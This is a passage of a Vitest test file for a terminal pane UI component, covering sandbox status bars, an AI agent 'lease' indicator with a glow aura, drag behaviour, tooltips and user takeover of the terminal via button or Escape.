import { describe, expect, it, beforeAll, beforeEach, afterEach, onTestFinished, vi } from 'vitest';
import { Terminal } from '@xterm/xterm';
import { FitAddon } from '@xterm/addon-fit';
import { TerminalSearchAddon } from '../terminal-search-addon';
import { enableRealCanvas } from '@/tests/real-canvas';
import { act, fireEvent, render, screen, waitFor } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { COPY_ON_SELECT_DEBOUNCE_MS, TerminalPane } from '../terminal-pane';
import { resetTerminalLeader } from '../terminal-leader';
import { terminalRegistry, type TerminalController } from '@/components/terminal/registry/terminal-registry';
import { useTerminalStore, type TerminalSession as TerminalSessionState } from '@/stores/terminalStore';
import { useTerminalBroadcastStore } from '@/stores/terminalBroadcastStore';
import { useAgentPermissionStore } from '@/stores/agentPermissionStore';
import { useAiPanelStore } from '@/stores/aiPanelStore';
import { useAiSettingsStore } from '@/stores/aiSettingsStore';
import { DEFAULT_SHORTCUTS, useAppStore } from '@/stores/appStore';
import { useAgentWorkspaceStore } from '@/stores/agentWorkspaceStore';
import { agentTerminalLeaseState } from '../agent-terminal-lease-state';
import { useTerminalTaskNavigation } from '../agent-terminal-task-navigation';
import terminalCss from '../../../styles/terminal.css?raw';

const toastMocks = vi.hoisted(() => ({ error: vi.fn() }));
const backingTerminals: Terminal[] = [];
beforeAll(enableRealCanvas);
afterEach(() => {
  useTerminalBroadcastStore.getState().configure('off');
  for (const terminal of backingTerminals.splice(0)) terminal.dispose();
});

vi.mock('@/hooks/useI18n', () => ({
  useI18n: () => ({
    t: (key: string) => key,
    ready: true,
    locale: 'en-US',
    setLocale: () => {},
  }),
}));

vi.mock('@/hooks/useToast', () => ({
  useToast: () => ({
    success: vi.fn(),
    error: toastMocks.error,
  }),
}));

vi.mock('@/components/terminal/registry/terminal-registry', async (importOriginal) => {
  const actual = await importOriginal<typeof import('@/components/terminal/registry/terminal-registry')>();
  return {
    resolveTerminalTheme: actual.resolveTerminalTheme,
    sanitizeBracketedPasteText: actual.sanitizeBracketedPasteText,
    terminalRegistry: {
      get: vi.fn(),
      create: vi.fn(),
      rebindSession: vi.fn(),
      dispose: vi.fn(),
      disposeAll: vi.fn(),
      subscribe: vi.fn(() => () => {}),
    },
  };
});

function makeSession(
  overrides: Partial<TerminalSessionState> = {},
): TerminalSessionState {
  return {
    sessionId: 's1',
    title: 'session',
    host: 'h',
    port: 22,
    username: 'u',
    status: 'connected',
    ...overrides,
  };
}

beforeEach(() => {
  vi.clearAllMocks();
  resetTerminalLeader();
  useTerminalBroadcastStore.getState().configure('off');
  useTerminalStore.setState({ sessions: [makeSession()] });
  useAppStore.setState({
    activeSection: 'terminal',
    terminalCopyOnSelect: true,
    terminalMultiLinePasteWarning: true,
    terminalLargePasteWarning: true,
    terminalTrimTrailingWhitespace: true,
    shortcuts: { ...DEFAULT_SHORTCUTS },
  });
  (terminalRegistry.get as ReturnType<typeof vi.fn>).mockReturnValue(undefined);
  agentTerminalLeaseState.clearAll();
  Object.assign(navigator, {
    clipboard: {
      writeText: vi.fn().mockResolvedValue(undefined),
      readText: vi.fn().mockResolvedValue(''),
    },
  });
});

function setAgentLease(overrides: Partial<Parameters<typeof agentTerminalLeaseState.set>[0]> = {}) {
  const requestTakeover = vi.fn();
  agentTerminalLeaseState.set({
    sessionId: 's1',
    agentSessionId: 'agent-session-123456789',
    taskId: 'task-1',
    operationId: 'operation-1',
    acquiredAtUnixMs: 1_000,
    state: 'acquired',
    commandDisplay: '[Agent] $ echo [REDACTED]',
    terminalOwned: true,
    inputBlocked: false,
    takeoverRequested: false,
    takeoverFailed: false,
    requestTakeover,
    ...overrides,
  });
  return requestTakeover;
}

function makeMockTerminal(selection = '') {
  const handlers: Array<(event: KeyboardEvent) => boolean> = [];
  const selectionHandlers: Array<() => void> = [];
  // Exercise the real xterm mount, fit, search and focus lifecycle while retaining
  // the existing interaction observations used by these legacy selection tests.
  const backingTerminal = new Terminal();
  const fitAddon = new FitAddon();
  const searchAddon = new TerminalSearchAddon();
  backingTerminal.loadAddon(fitAddon);
  backingTerminal.loadAddon(searchAddon);
  const element = document.createElement('div');
  backingTerminals.push(backingTerminal);
  const terminal = Object.create(backingTerminal, Object.getOwnPropertyDescriptors({
    getSelection: vi.fn().mockReturnValue(selection),
    getSelectionPosition: vi.fn().mockReturnValue(
      selection
        ? { start: { x: 5, y: 2 }, end: { x: 9, y: 2 } }
        : undefined,
    ),
    hasSelection: vi.fn().mockReturnValue(Boolean(selection)),
    clearSelection: vi.fn(),
    select: vi.fn(),
    selectAll: vi.fn(),
    clear: vi.fn(),
    write: vi.fn(),
    paste: vi.fn(),
    element,
    onSelectionChange: vi.fn((handler: () => void) => {
      selectionHandlers.push(handler);
      return { dispose: vi.fn() };
    }),
    attachCustomKeyEventHandler: vi.fn((handler) => {
      handlers.push(handler);
    }),
    getCustomKeyEventHandlers: () => handlers,
    getSelectionChangeHandlers: () => selectionHandlers,
  })) as import('@xterm/xterm').Terminal & {
    getCustomKeyEventHandlers: () => Array<(event: KeyboardEvent) => boolean>;
    getSelectionChangeHandlers: () => Array<() => void>;
  };

  const controller = {
    terminal,
    searchAddon,
    attach: vi.fn((host: HTMLElement) => {
      host.appendChild(element);
      if (!backingTerminal.element) backingTerminal.open(element);
    }),
    detach: vi.fn(() => element.remove()),
    fit: vi.fn(() => fitAddon.fit()),
    focus: vi.fn(() => backingTerminal.focus()),
    pasteUserText: vi.fn((text: string, broadcast = false) => {
      if (!broadcast) terminal.paste(text);
    }),
  } satisfies Pick<TerminalController, 'terminal' | 'searchAddon' | 'attach' | 'detach' | 'fit' | 'focus' | 'pasteUserText'>;

  Object.assign(terminal, { __controller: controller });
  (terminalRegistry.get as ReturnType<typeof vi.fn>).mockReturnValue(controller);
  return terminal;
}

function mouseEventAt(
  type: string,
  timeStamp: number,
  init: MouseEventInit,
): MouseEvent {
  const event = new MouseEvent(type, {
    ...init,
    detail: init.detail ?? (type === 'mousedown' || type === 'mouseup' ? 1 : 0),
  });
  Object.defineProperty(event, 'timeStamp', { value: timeStamp });
  return event;
}

describe('TerminalPane', () => {
  it('attaches the real xterm before fitting the visible pane', () => {
    const terminal = makeMockTerminal();
    const controller = terminalRegistry.get('s1')!;
    const { container } = render(<TerminalPane activeSession={makeSession()} />);
    expect(container.querySelector('.xterm textarea')).toBeInTheDocument();
    expect(controller.fit).toHaveBeenCalledOnce();
    expect(vi.mocked(controller.attach).mock.invocationCallOrder[0])
      .toBeLessThan(vi.mocked(controller.fit).mock.invocationCallOrder[0]);
    expect(terminal.element?.isConnected).toBe(true);
    act(() => controller.focus());
    expect(document.activeElement).toBe(container.querySelector('.xterm textarea'));
  });

  it('defers mounting and fitting a hidden pane and detaches it when hidden again', () => {
    const terminal = makeMockTerminal();
    const controller = terminalRegistry.get('s1')!;
    const session = makeSession();
    const view = render(<TerminalPane activeSession={session} isVisible={false} />);
    expect(controller.attach).not.toHaveBeenCalled();
    expect(controller.fit).not.toHaveBeenCalled();
    expect(terminal.element?.isConnected).toBe(false);

    view.rerender(<TerminalPane activeSession={session} isVisible />);
    expect(view.container.querySelector('.xterm textarea')).toBeInTheDocument();
    expect(controller.fit).toHaveBeenCalledOnce();

    view.rerender(<TerminalPane activeSession={session} isVisible={false} />);
    expect(controller.detach).toHaveBeenCalledOnce();
    expect(controller.fit).toHaveBeenCalledOnce();
    expect(terminal.element?.isConnected).toBe(false);
  });

  it('renders the pane host without a search toggle button', () => {
    const { container } = render(<TerminalPane activeSession={makeSession()} />);
    expect(screen.queryByRole('button', { name: 'terminal.tab.search' })).not.toBeInTheDocument();
    expect(container.querySelector('div.h-full.w-full.p-0')).toBeInTheDocument();
    expect(screen.queryByTestId('agent-terminal-lease-bar')).not.toBeInTheDocument();
    expect(screen.queryByTestId('agent-visible-terminal-aura')).not.toBeInTheDocument();
  });

  it('keeps the sandbox bar at a fixed header height with the workspace scope and network policy', () => {
    const previousSettings = useAiSettingsStore.getState();
    useAiSettingsStore.setState({ agentSandboxEnabled: true, agentSandboxNetworkMode: 'blocked', agentSandboxNetworkAllowlist: [] });
    onTestFinished(() => useAiSettingsStore.setState(previousSettings, true));
    const sandboxSession = makeSession({
      host: 'local',
      port: 0,
      ptyInfo: {
        transportKind: 'localPty',
        sandboxBinding: {
          agentSessionId: 'agent-sandbox',
          kind: 'macNono',
          workspaceRoot: '/sandbox/workspace',
          policyDigest: 'digest',
          networkMode: 'blocked',
        },
      },
    });
    const view = render(<TerminalPane activeSession={sandboxSession} />);
    const bar = view.container.querySelector('[data-terminal-sandbox-bar]');
    expect(bar).toHaveTextContent('terminal.sandbox.bannerLabel · ai.sandboxStatus.networkBlocked');
    expect(bar).toHaveClass('h-8', 'shrink-0', 'border-b-[0.5px]');
    expect(bar).not.toHaveClass('py-1', 'flex-wrap');

    view.rerender(<TerminalPane activeSession={{ ...sandboxSession, status: 'disconnected' }} />);
    const restartBar = view.container.querySelector('[data-terminal-sandbox-bar]');
    expect(restartBar).toContainElement(screen.getByRole('button', { name: 'terminal.sandbox.restart' }));
    expect(restartBar).toHaveClass('h-8');
  });

  it('unifies fixed height and shared tooltips across terminal top status bars', async () => {
    const previousSettings = useAiSettingsStore.getState();
    useAiSettingsStore.setState({ agentSandboxEnabled: true, agentSandboxNetworkMode: 'devRegistries', agentSandboxNetworkAllowlist: [] });
    onTestFinished(() => useAiSettingsStore.setState(previousSettings, true));
    const driftedSandboxSession = makeSession({
      host: 'local',
      port: 0,
      profileId: 'p-1',
      readOnly: true,
      nativeRecoveryRequired: true,
      ptyInfo: {
        transportKind: 'localPty',
        sandboxBinding: {
          agentSessionId: 'agent-sandbox',
          kind: 'macNono',
          workspaceRoot: '/sandbox/workspace',
          policyDigest: 'digest',
          networkMode: 'blocked',
        },
      },
    });
    useTerminalStore.getState().addDetectedRemotePort(driftedSandboxSession.sessionId, {
      port: 18080,
      scheme: 'http',
      processName: 'python3',
      detectedAt: 1,
    });
    onTestFinished(() => {
      useTerminalStore.setState({ detectedPortsBySession: {}, dismissedPortsBySession: {} });
    });
    const view = render(<TerminalPane activeSession={driftedSandboxSession} />);
    const sandboxBar = view.container.querySelector<HTMLElement>('[data-terminal-sandbox-bar]');
    const readOnlyBar = view.container.querySelector<HTMLElement>('[data-terminal-readonly-bar]');
    const recoveryBar = view.container.querySelector<HTMLElement>('[data-terminal-recovery-bar]');
    const detectedPortBar = view.container.querySelector<HTMLElement>('[data-terminal-detected-port-bar]');

    for (const bar of [sandboxBar, readOnlyBar, recoveryBar, detectedPortBar]) {
      expect(bar).not.toBeNull();
      expect(bar).toHaveClass('h-8', 'shrink-0', 'border-b-[0.5px]', 'border-border/50', 'pl-3', 'pr-1');
      expect(bar).not.toHaveClass('py-1', 'flex-wrap', 'px-2.5');
      expect(bar?.querySelector('[title]')).toBeNull();
    }

    const driftLabel = screen.getByText('terminal.sandbox.policyDriftBanner');
    expect(driftLabel).toHaveClass('truncate');
    await act(async () => {
      driftLabel.focus();
    });
    await waitFor(() => {
      expect(screen.getByRole('tooltip')).toHaveTextContent('terminal.sandbox.policyDriftBanner');
    });
    await userEvent.keyboard('{Escape}');

    view.rerender(
      <TerminalPane
        activeSession={makeSession({
          integrationState: 'ready',
          uncertainCommand: {
            agentSessionId: 'agent-1',
            operationId: 'op-1',
            startObserved: true,
          },
        })}
      />,
    );
    const foregroundBar = view.container.querySelector<HTMLElement>('[data-terminal-recovery-bar]');
    expect(foregroundBar).toHaveClass('h-8', 'shrink-0', 'border-b-[0.5px]', 'border-border/50');
    expect(foregroundBar).not.toHaveClass('py-1', 'flex-wrap');
    expect(foregroundBar).toHaveTextContent('terminal.notice.foregroundProgramTakeoverRequired');
  });

  it('shows a floating Agent lease bar and perimeter aura while active', () => {
    setAgentLease();
    const { container } = render(<TerminalPane activeSession={makeSession()} />);
    const bar = screen.getByTestId('agent-terminal-lease-bar');
    expect(bar).toHaveAttribute('data-operation-id', 'operation-1');
    expect(bar).toHaveTextContent('terminal.agentLease.visibleCommandLabel');
    expect(bar).toHaveTextContent('terminal.agentLease.commandRunning');
    expect(bar).toHaveTextContent('terminal.agentLease.inputLockedLabel');
    expect(bar).not.toHaveTextContent('terminal.agentLease.runtime');
    expect(bar.querySelector('[aria-label="terminal.agentLease.runtime"]')).toBeNull();
    expect(bar).toHaveClass('@container/terminal-lease', 'pointer-events-none', 'absolute', 'justify-end');
    expect(bar.querySelector('[title]')).toBeNull();
    expect(bar.firstElementChild).toHaveClass('agent-terminal-lease-pill', 'rounded-full', 'border', 'backdrop-blur-md', 'cursor-default');
    expect(bar.firstElementChild).not.toHaveClass('cursor-grab');
    expect(bar.firstElementChild).not.toHaveClass('overflow-hidden');
    expect(screen.getByTestId('agent-terminal-lease-identity')).toHaveClass('agent-terminal-lease-dot');
    expect(screen.getByRole('button', { name: 'terminal.agentLease.takeover' })).toHaveAttribute('data-variant', 'soft');
    expect(screen.getByTestId('agent-visible-terminal-aura'))
      .toHaveClass('agent-visible-terminal-aura', 'pointer-events-none', 'absolute', 'inset-0');
    const lightAuraBlock = terminalCss.match(/(?:^|\n)\.agent-visible-terminal-aura\s*\{[^}]+\}/)?.[0] ?? '';
    const dotBlock = terminalCss.match(/(?:^|\n)\.agent-terminal-lease-dot\s*\{[^}]+\}/)?.[0] ?? '';
    const pillBlock = terminalCss.match(/(?:^|\n)\.agent-terminal-lease-pill\s*\{[^}]+\}/)?.[0] ?? '';
    expect(dotBlock).not.toContain('animation:');
    expect(terminalCss).not.toContain('agent-terminal-lease-identity-active');
    expect(terminalCss).not.toContain('terminal-agent-badge-pulse');
    expect(terminalCss).not.toContain('terminal-agent-lease-wave');
    expect(terminalCss).not.toContain('--agent-lease-pill-width');
    expect(pillBlock).toContain('width: fit-content;');
    expect(pillBlock).toContain('transition: none;');
    const lightBeforeBlock = terminalCss.match(/(?:^|\n)\.agent-visible-terminal-aura::before\s*\{[^}]+\}/)?.[0] ?? '';
    const lightAfterBlock = terminalCss.match(/(?:^|\n)\.agent-visible-terminal-aura::after\s*\{[^}]+\}/)?.[0] ?? '';
    const darkBeforeBlock = terminalCss.match(/\[data-theme='dark'\]\s+\.agent-visible-terminal-aura::before\s*\{[^}]+\}/)?.[0] ?? '';
    const darkAfterBlock = terminalCss.match(/\[data-theme='dark'\]\s+\.agent-visible-terminal-aura::after\s*\{[^}]+\}/)?.[0] ?? '';
    const breatheKeyframes = terminalCss.match(/@keyframes\s+terminal-agent-glow-breathe\s*\{[\s\S]*?\n\}/)?.[0] ?? '';
    const orbitKeyframes = terminalCss.match(/@keyframes\s+terminal-agent-glow-orbit\s*\{[\s\S]*?\n\}/)?.[0] ?? '';
    const reducedMotionBlock = terminalCss.match(/@media\s*\(prefers-reduced-motion:\s*reduce\)\s*\{\s*\.agent-visible-terminal-aura::before[\s\S]*?\n\}/)?.[0] ?? '';
    const extractBaseGlowPercent = (block: string) => Number(
      block.match(/background:\s*color-mix\(in srgb,\s*var\(--terminal-agent-glow(?:-[a-z]+)?\)\s+([\d.]+)%/)?.[1] ?? 0,
    );
    const extractOrbitDurationSeconds = (block: string) => Number(
      block.match(/animation:\s*terminal-agent-glow-orbit\s+([\d.]+)s/)?.[1] ?? 0,
    );
    const extractSegmentEndDegrees = (block: string) => Number(
      block.match(/transparent\s+([\d.]+)deg,\s*transparent\s+360deg/)?.[1] ?? 360,
    );
    const extractPeakSegmentPercent = (block: string) => Math.max(
      0,
      ...[...block.matchAll(/var\(--terminal-agent-glow(?:-[a-z]+)?\)\s+([\d.]+)%/g)].map(match => Number(match[1])),
    );
    expect(lightAuraBlock).not.toContain('box-shadow');
    expect(lightAuraBlock).not.toContain('border');
    expect(lightAuraBlock).toContain('container-type: size');
    expect(lightAuraBlock).toContain('mask-image:');
    expect(lightAuraBlock).toContain('-webkit-mask-image:');
    expect(lightAuraBlock).toContain('to bottom');
    expect(lightAuraBlock).toContain('to top');
    expect(lightAuraBlock).toContain('to right');
    expect(lightAuraBlock).toContain('to left');
    expect(lightBeforeBlock).toContain('terminal-agent-glow-breathe');
    expect(lightBeforeBlock).not.toContain('box-shadow');
    expect(lightBeforeBlock).not.toContain('border');
    expect(darkBeforeBlock).not.toContain('box-shadow');
    expect(darkBeforeBlock).not.toContain('border');
    expect(lightAfterBlock).toContain('conic-gradient');
    expect(lightAfterBlock).toContain('terminal-agent-glow-orbit');
    expect(lightAfterBlock).toContain('--terminal-agent-glow-highlight');
    expect(lightAfterBlock).toContain('--terminal-agent-glow-accent');
    expect(darkAfterBlock).toContain('conic-gradient');
    expect(breatheKeyframes).toContain('opacity:');
    expect(orbitKeyframes).toContain('rotate(360deg)');
    expect(reducedMotionBlock).toContain('.agent-visible-terminal-aura::before');
    expect(reducedMotionBlock).toContain('.agent-visible-terminal-aura::after');
    const lightBasePercent = extractBaseGlowPercent(lightBeforeBlock);
    const darkBasePercent = extractBaseGlowPercent(darkBeforeBlock);
    const orbitDuration = extractOrbitDurationSeconds(lightAfterBlock);
    const lightSegmentSpan = extractSegmentEndDegrees(lightAfterBlock);
    const darkSegmentSpan = extractSegmentEndDegrees(darkAfterBlock);
    const lightPeakPercent = extractPeakSegmentPercent(lightAfterBlock);
    const darkPeakPercent = extractPeakSegmentPercent(darkAfterBlock);
    expect(lightBasePercent).toBeGreaterThanOrEqual(1);
    expect(lightBasePercent).toBeLessThanOrEqual(3);
    expect(darkBasePercent).toBeGreaterThanOrEqual(2);
    expect(darkBasePercent).toBeLessThanOrEqual(5);
    expect(darkBasePercent).toBeGreaterThan(lightBasePercent);
    expect(orbitDuration).toBeGreaterThanOrEqual(3);
    expect(orbitDuration).toBeLessThanOrEqual(6);
    expect(lightSegmentSpan).toBeGreaterThanOrEqual(50);
    expect(lightSegmentSpan).toBeLessThanOrEqual(110);
    expect(darkSegmentSpan).toBe(lightSegmentSpan);
    expect(lightPeakPercent).toBeGreaterThanOrEqual(40);
    expect(darkPeakPercent).toBeGreaterThan(lightPeakPercent);
    expect(bar).not.toHaveTextContent('[Agent] $ echo [REDACTED]');
    expect(screen.getByRole('button', { name: 'terminal.agentLease.takeover' }))
      .toHaveAttribute('data-slot', 'button');
    expect(screen.getByRole('button', { name: 'terminal.agentLease.takeover' }))
      .toHaveClass('gap-1');
    expect(container.querySelector('.min-h-0.flex-1')).toContainElement(bar);
    expect(container.querySelector('.min-h-0.flex-1')).toContainElement(
      container.querySelector('div.h-full.w-full.p-0'),
    );

    act(() => agentTerminalLeaseState.clear('s1', 'operation-1'));
    expect(screen.queryByTestId('agent-terminal-lease-bar')).not.toBeInTheDocument();
    expect(screen.queryByTestId('agent-visible-terminal-aura')).not.toBeInTheDocument();
  });

  it('supports dragging the floating Agent lease bar within terminal bounds without interfering with takeover', () => {
    const requestTakeover = setAgentLease();
    const rafCallbacks: FrameRequestCallback[] = [];
    const rafSpy = vi.spyOn(window, 'requestAnimationFrame').mockImplementation((cb) => {
      rafCallbacks.push(cb);
      return rafCallbacks.length;
    });
    const cancelRafSpy = vi.spyOn(window, 'cancelAnimationFrame').mockImplementation(() => {});
    const flushRaf = () => {
      while (rafCallbacks.length > 0) {
        rafCallbacks.shift()?.(performance.now());
      }
    };
    try {
      render(<TerminalPane activeSession={makeSession()} />);

      const bar = screen.getByTestId('agent-terminal-lease-bar');
      const host = bar.parentElement as HTMLElement;
      const pill = bar.firstElementChild as HTMLElement;
      const takeoverButton = screen.getByRole('button', { name: 'terminal.agentLease.takeover' });

      expect(bar.querySelector('[title]')).toBeNull();

      vi.spyOn(host, 'getBoundingClientRect').mockReturnValue(new DOMRect(0, 0, 800, 400));
      vi.spyOn(bar, 'getBoundingClientRect').mockReturnValue(new DOMRect(8, 8, 784, 30));
      const pillRectSpy = vi.spyOn(pill, 'getBoundingClientRect').mockReturnValue(new DOMRect(492, 8, 300, 30));

      // Dragging starting on the takeover button must not move the bar.
      fireEvent.pointerDown(takeoverButton, { pointerId: 1, button: 0, clientX: 740, clientY: 20 });
      fireEvent.pointerMove(window, { pointerId: 1, clientX: 620, clientY: 160 });
      flushRaf();
      fireEvent.pointerUp(window, { pointerId: 1, clientX: 620, clientY: 160 });
      expect(pill.style.transform).toBe('');
      expect(pill.style.left).toBe('');
      expect(pill.style.top).toBe('');
      fireEvent.click(takeoverButton);
      expect(requestTakeover).toHaveBeenCalledOnce();

      // Dragging the pill moves it via GPU transform without re-measuring bounds per move.
      pillRectSpy.mockClear();
      fireEvent.pointerDown(pill, { pointerId: 2, button: 0, clientX: 600, clientY: 20 });
      expect(pill).toHaveAttribute('data-dragging', 'true');
      expect(pill).toHaveClass('cursor-grabbing');
      expect(pillRectSpy).toHaveBeenCalledTimes(1);
      fireEvent.pointerMove(window, { pointerId: 2, clientX: 480, clientY: 140 });
      expect(pillRectSpy).toHaveBeenCalledTimes(1);
      flushRaf();
      expect(pill.style.transform).toBe('translate3d(-120px, 120px, 0)');
      expect(pill.style.left).toBe('');
      expect(pill.style.top).toBe('');

      // Excess drag beyond pane bounds clamps to minX = -(784 - 300) = -484, maxX = 0, and maxY = 400 - 16 - 30 = 354.
      fireEvent.pointerMove(window, { pointerId: 2, clientX: -500, clientY: 900 });
      flushRaf();
      expect(pill.style.transform).toBe('translate3d(-484px, 354px, 0)');
      fireEvent.pointerMove(window, { pointerId: 2, clientX: 1200, clientY: -200 });
      flushRaf();
      expect(pill.style.transform).toBe('');
      // Releasing before rAF fires still flushes the final position synchronously.
      fireEvent.pointerMove(window, { pointerId: 2, clientX: 520, clientY: 110 });
      fireEvent.pointerUp(window, { pointerId: 2, clientX: 520, clientY: 110 });
      expect(pill).not.toHaveAttribute('data-dragging');
      expect(pill).toHaveClass('cursor-default');
      expect(pill.style.transform).toBe('translate3d(-80px, 90px, 0)');
      expect(pillRectSpy).toHaveBeenCalledTimes(1);

      // Position persists across a subsequent lease in the same terminal pane.
      act(() => agentTerminalLeaseState.clear('s1', 'operation-1'));
      expect(screen.queryByTestId('agent-terminal-lease-bar')).not.toBeInTheDocument();
      act(() => { setAgentLease({ operationId: 'operation-2' }); });
      const nextPill = screen.getByTestId('agent-terminal-lease-bar').firstElementChild as HTMLElement;
      expect(nextPill.style.transform).toBe('translate3d(-80px, 90px, 0)');

      // Double-clicking the draggable pill resets its position.
      fireEvent.doubleClick(nextPill);
      expect(nextPill.style.transform).toBe('');
    } finally {
      rafSpy.mockRestore();
      cancelRafSpy.mockRestore();
    }
  });

  it('formats the floating lease tooltip with separated metadata and command preview without break-all', async () => {
    setAgentLease({
      terminalOwned: false,
      commandDisplay: "date '+%Y-%m-%d %H:%M:%S %Z %z'; date -u '+%Y-%m-%d %H:%M:%S UTC'; uptime",
    });
    render(<TerminalPane activeSession={makeSession()} />);

    const status = screen.getByTestId('agent-terminal-lease-bar').querySelector('.agent-terminal-lease-status') as HTMLElement;
    await userEvent.hover(status);
    const tooltip = await waitFor(() => {
      const element = document.querySelector<HTMLElement>('[data-slot="tooltip-content"]');
      expect(element).not.toBeNull();
      return element!;
    });
    expect(tooltip).toHaveClass('break-normal', 'wrap-anywhere');
    expect(tooltip).not.toHaveClass('break-all');
    expect(tooltip).toHaveTextContent('terminal.agentLease.visibleCommandLabel');
    expect(tooltip).toHaveTextContent('terminal.agentLease.inputLockedLabel');
    expect(tooltip.parentElement).toHaveStyle({ transform: 'translate(0px, 6px)' });
    const command = tooltip.querySelector('.font-mono');
    expect(command).toHaveTextContent("date '+%Y-%m-%d %H:%M:%S %Z %z'; date -u '+%Y-%m-%d %H:%M:%S UTC'; uptime");
    expect(command).toHaveClass('line-clamp-3', 'wrap-anywhere');
    expect(command).not.toHaveClass('break-all');
  });

  it('lets the floating lease pill size naturally to its current label without locking a high-watermark width', () => {
    setAgentLease({ terminalOwned: false });
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);

    const bar = screen.getByTestId('agent-terminal-lease-bar');
    const pill = bar.firstElementChild as HTMLElement;
    expect(pill.style.getPropertyValue('--agent-lease-pill-width')).toBe('');
    expect(pill.querySelector('.agent-terminal-lease-description')).toHaveTextContent('terminal.agentLease.turnRunning');

    act(() => { setAgentLease({ terminalOwned: true }); });
    expect(pill.style.getPropertyValue('--agent-lease-pill-width')).toBe('');
    expect(pill.querySelector('.agent-terminal-lease-description')).toHaveTextContent('terminal.agentLease.commandRunning');

    act(() => { setAgentLease({ terminalOwned: false }); });
    expect(pill.style.getPropertyValue('--agent-lease-pill-width')).toBe('');
    expect(pill.querySelector('.agent-terminal-lease-description')).toHaveTextContent('terminal.agentLease.turnRunning');

    const firstEscape = new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true });
    act(() => { terminal.getCustomKeyEventHandlers()[0](firstEscape); });
    expect(pill.style.getPropertyValue('--agent-lease-pill-width')).toBe('');
    expect(pill.querySelector('.agent-terminal-lease-description')).toHaveTextContent('terminal.agentLease.pressEscAgainTakeover');

    act(() => { setAgentLease({ terminalOwned: false, takeoverRequested: true }); });
    expect(pill.style.getPropertyValue('--agent-lease-pill-width')).toBe('');
    expect(pill.querySelector('.agent-terminal-lease-description')).toHaveTextContent('terminal.agentLease.turnRunning');
  });

  it('hides the lease bar and aura when visible commands are idle', () => {
    useAgentPermissionStore.getState().setExecutionSurface('s1', 'boundTerminal');
    try {
      const { unmount } = render(<TerminalPane activeSession={makeSession()} />);
      expect(screen.queryByTestId('agent-terminal-lease-bar')).not.toBeInTheDocument();
      expect(screen.queryByTestId('agent-visible-terminal-aura')).not.toBeInTheDocument();
      unmount();
    } finally {
      useAgentPermissionStore.getState().setExecutionSurface('s1', 'direct');
    }
  });

  it('routes the takeover button and Escape through the lease action', async () => {
    const requestTakeover = setAgentLease();
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);

    await userEvent.click(screen.getByRole('button', { name: 'terminal.agentLease.takeover' }));
    expect(requestTakeover).toHaveBeenCalledOnce();

    act(() => {
      agentTerminalLeaseState.update('s1', 'operation-1', (lease) => ({
        ...lease,
        takeoverRequested: true,
      }));
    });
    const pendingButton = screen.getByRole('button', { name: 'terminal.agentLease.takingOver' });
    expect(pendingButton).toBeDisabled();
    expect(pendingButton).toHaveAttribute('aria-busy', 'true');
    expect(pendingButton).toHaveTextContent('terminal.agentLease.takingOver');
    expect(pendingButton.querySelector('svg')).not.toBeInTheDocument();

    const escape = new KeyboardEvent('keydown', {
      key: 'Escape',
      bubbles: true,
      cancelable: true,
    });
    expect(terminal.getCustomKeyEventHandlers()[0](escape)).toBe(false);
    expect(escape.defaultPrevented).toBe(true);
    expect(requestTakeover).toHaveBeenCalledTimes(2);
  });

  it('announces a blocked input accessibly without removing the lease bar', () => {
    setAgentLease();
    render(<TerminalPane activeSession={makeSession()} />);

    act(() => {
      agentTerminalLeaseState.update('s1', 'operation-1', (lease) => ({
        ...lease,
        inputBlocked: true,
      }));
    });

    const bar = screen.getByTestId('agent-terminal-lease-bar');
    expect(bar).toContainElement(screen.getByRole('status', { name: '' }));
    expect(screen.getByRole('status', { name: '' })).toHaveAttribute('aria-live', 'polite');
    expect(bar).toHaveTextContent('terminal.agentLease.inputBlockedAccessibleHint');
    const prompt = screen.getByRole('status', {
      name: 'terminal.agentLease.inputBlockedPrompt',
    });
    expect(prompt).toHaveTextContent('terminal.agentLease.inputBlockedPrompt');
    expect(prompt).toHaveClass('pointer-events-none', 'absolute', 'inset-0');
    expect(prompt.querySelectorAll('.animate-pulse')).toHaveLength(0);
  });

  it('keeps cancellation available between commands while terminal input stays locked', async () => {
    const requestTakeover = setAgentLease({ terminalOwned: false });
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);

    const bar = screen.getByTestId('agent-terminal-lease-bar');
    expect(bar).toHaveTextContent('terminal.agentLease.turnRunning');
    expect(bar).toHaveTextContent('terminal.agentLease.inputLockedLabel');
    expect(bar).not.toHaveTextContent('terminal.agentLease.inputAvailableLabel');
    expect(screen.getByTestId('agent-visible-terminal-aura')).toBeInTheDocument();
    await userEvent.click(screen.getByRole('button', { name: 'terminal.agentLease.takeover' }));
    expect(requestTakeover).toHaveBeenCalledOnce();
    const firstEscape = new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true });
    act(() => {
      expect(terminal.getCustomKeyEventHandlers()[0](firstEscape)).toBe(false);
    });
    expect(firstEscape.defaultPrevented).toBe(true);
    expect(requestTakeover).toHaveBeenCalledTimes(1);
    expect(bar).toHaveTextContent('terminal.agentLease.pressEscAgainTakeover');

    const secondEscape = new KeyboardEvent('keydown', { key: 'Escape', bubbles: true, cancelable: true });
    act(() => {
      expect(terminal.getCustomKeyEventHandlers()[0](secondEscape)).toBe(false);
    });
    expect(secondEscape.defaultPrevented).toBe(true);
    expect(requestTakeover).toHaveBeenCalledTimes(2);
  });

  it('shows recovery status instead of turnRunning in the lease bar when native input recovery is required', () => {
    setAgentLease({ terminalOwned: false });
    render(<TerminalPane activeSession={makeSession({ nativeRecoveryRequired: true })} />);

    const bar = screen.getByTestId('agent-terminal-lease-bar');
    expect(bar).toHaveTextContent('terminal.agentLease.inputRecoveryRequired');
    expect(bar).toHaveTextContent('terminal.agentLease.recoveryReconnectHint');
    expect(bar).not.toHaveTextContent('terminal.agentLease.turnRunning');
    expect(screen.getByRole('button', { name: 'terminal.agentLease.takeover' })).toBeEnabled();
  });

  it('shows visibleCommandUnavailable instead of visibleCommandLabel when terminal integration is unavailable', () => {
    setAgentLease({ terminalOwned: false });
    render(<TerminalPane activeSession={makeSession({ integrationState: 'unavailable' })} />);

    const bar = screen.getByTestId('agent-terminal-lease-bar');
    expect(bar).toHaveTextContent('terminal.agentLease.turnRunning');
    expect(bar).toHaveTextContent('terminal.agentLease.visibleCommandUnavailable');
